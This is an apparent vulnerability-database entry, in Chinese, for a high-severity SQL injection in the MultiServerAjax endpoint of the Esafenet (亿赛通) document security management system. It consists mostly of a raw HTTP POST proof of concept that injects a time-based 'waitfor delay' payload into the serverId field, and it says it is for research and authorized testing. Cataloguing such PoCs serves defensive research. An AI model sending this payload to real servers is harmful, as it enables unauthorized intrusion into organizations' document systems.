---
title: 亿赛通电子文档安全管理系统 MultiServerAjax SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 亿赛通电子文档安全管理系统
published: '2024-05-22'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/3bc60114-53ce-4e38-b744-c9d15413cdcb
biupoc_url: https://poc.biu.life/ti/I8e05Tpx_-llnAhbHb4MdPx-Bc-wupJAHZt-O1JNBh5JR4M3xAqwmhMmXq8LaegIHDSWx5kmt3txhepE7VWrYjgd9_KQ9RqRZUfoUcSiZsPGElCHUUMxWquIwbhp5FsDO24
references: []
---

# 亿赛通电子文档安全管理系统 MultiServerAjax SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/I8e05Tpx_-llnAhbHb4MdPx-Bc-wupJAHZt-O1JNBh5JR4M3xAqwmhMmXq8LaegIHDSWx5kmt3txhepE7VWrYjgd9_KQ9RqRZUfoUcSiZsPGElCHUUMxWquIwbhp5FsDO24) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：亿赛通电子文档安全管理系统
- **收录日期**：2024-05-22
- **PoC 状态**：Public

## 描述

亿赛通电子文档安全管理系统MultiServerAjax SQL注入漏洞

## PoC

```http
POST /CDGServer3/js/../MultiServerAjax HTTP/1.1
Host: your-ip
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.77 Safari/537.36
Content-Type: application/x-www-form-urlencoded

command=delServer&serverId=-1'waitfor delay '0:0:5'--
```

独立文件：[`pocs/2024/2024_亿赛通电子文档安全管理系统-multiserverajax-sql注入漏洞.http`](../../pocs/2024/2024_亿赛通电子文档安全管理系统-multiserverajax-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/3bc60114-53ce-4e38-b744-c9d15413cdcb
- 无
